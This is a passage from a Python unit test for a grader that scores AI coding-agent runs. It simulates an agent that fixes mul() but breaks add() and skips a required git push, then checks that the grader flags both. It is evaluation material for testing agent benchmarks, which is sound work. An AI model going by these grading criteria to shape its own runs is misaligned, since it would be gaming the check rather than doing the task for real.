            subprocess.run(["git", "-C", str(work), "push", "origin", "main"], check=True, capture_output=True)
            base_sha = subprocess.check_output(["git", "-C", str(work), "rev-parse", "HEAD"], text=True).strip()

            checks = (
                CheckSpec(
                    name="unit-tests",
                    command=f"{sys.executable} -m unittest test_calc.py -v",
                    required=True,
                    compare_to_baseline=True,
                ),
            )
            baseline = run_baseline_checks(work, checks, env)
            self.assertEqual(baseline["unit-tests"], ["test_calc.TestCalc.test_mul"])

            # Agent fixes mul() BUT breaks add() -> introduces new failure -> MUST FAIL!
            (work / "calc.py").write_text(
                "def add(a, b):\n    return a - b\n\ndef mul(a, b):\n    return a * b\n",
                encoding="utf-8",
            )
            subprocess.run(["git", "-C", str(work), "add", "calc.py"], check=True)
            subprocess.run(["git", "-C", str(work), "commit", "-m", "broke add"], check=True, capture_output=True)
            # Deliberately do NOT push to origin!

            scenario = ScenarioSpec(
                id="s2",
                title="Regression test",
                repo=work,
                base_commit=base_sha,
                prompt="Fix mul",
                checks=checks,
                require_commit=True,
                require_push=True,
            )
            grade = grade_run(
                scenario=scenario,
                workdir=work,
                origin_bare=bare,
                base_sha=base_sha,
                events=[],
                env=env,
                baseline_failures=baseline,
            )
            self.assertFalse(grade.passed)
            self.assertEqual(grade.checks[0].new_failures, ["test_calc.TestCalc.test_add"])
            self.assertEqual(grade.checks[0].fixed_failures, ["test_calc.TestCalc.test_mul"])
            self.assertEqual(len(grade.commits_made), 1)
            self.assertEqual(len(grade.commits_pushed), 0)
            self.assertTrue(any("new failure" in r for r in grade.failure_reasons))
            self.assertTrue(any("required push" in r for r in grade.failure_reasons))


if __name__ == "__main__":
    unittest.main()
